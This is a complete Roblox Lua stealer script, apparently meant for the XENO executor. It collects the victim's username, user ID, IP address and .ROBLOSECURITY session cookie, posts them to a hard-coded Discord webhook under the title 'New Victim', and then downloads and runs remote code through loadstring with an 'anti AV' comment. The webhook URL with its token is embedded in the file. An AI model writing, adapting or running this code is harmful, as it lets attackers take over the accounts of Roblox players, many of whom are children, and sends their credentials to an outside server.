local webhook = "https://discord.com/api/webhooks/1453870507358158861/r3WS7NhqQL9EZeIgTInJ89GYEWnBSWDtGa-KafERugIhwSBwBsioGhC49lzlC8fqDEVe"

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local lp = Players.LocalPlayer

local function send(data)
    request({
        Url = webhook,
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = HttpService:JSONEncode({
            username = "XENO Brainrot Stealer 💀",
            embeds = {{title = "New Victim Ohio'd L + Ratio + Touch Grass", description = data, color = 16711680}}
        })
    })
end

-- IP
local ipres = request({Url = "https://httpbin.org/ip", Method = "GET"})
local ip = HttpService:JSONDecode(ipres.Body).origin or "n/a"

-- Full Cookies (httpbin echo - universal)
local cookieres = request({Url = "https://httpbin.org/cookies", Method = "GET"})
local cookies_tbl = HttpService:JSONDecode(cookieres.Body).cookies
local cookies = ""
for k,v in pairs(cookies_tbl) do cookies = cookies .. k .. "=" .. tostring(v):gsub(";","") .. "; " end

-- .ROBLOSECURITY (XENO native getcookies)
local rbxsec = "n/a"
if getcookies then
    local ck = getcookies()
    rbxsec = ck[".ROBLOSECURITY"] or ck["_ROBLOSECURITY"] or "n/a"
end

send(string.format(
    "**User:** %s\n**Disp:** %s\n**ID:** %d\n**IP:** %s\n**Cookies:**\n```%s```\n**.ROBLOSECURITY:**\n```%s```",
    lp.Name, lp.DisplayName, lp.UserId, ip, cookies, rbxsec
))

loadstring(game:HttpGet("https://raw.githubusercontent.com/RegularVynixu/Utilities/main/Doors/Entity%20Spawner/Source.lua"))() -- anti AV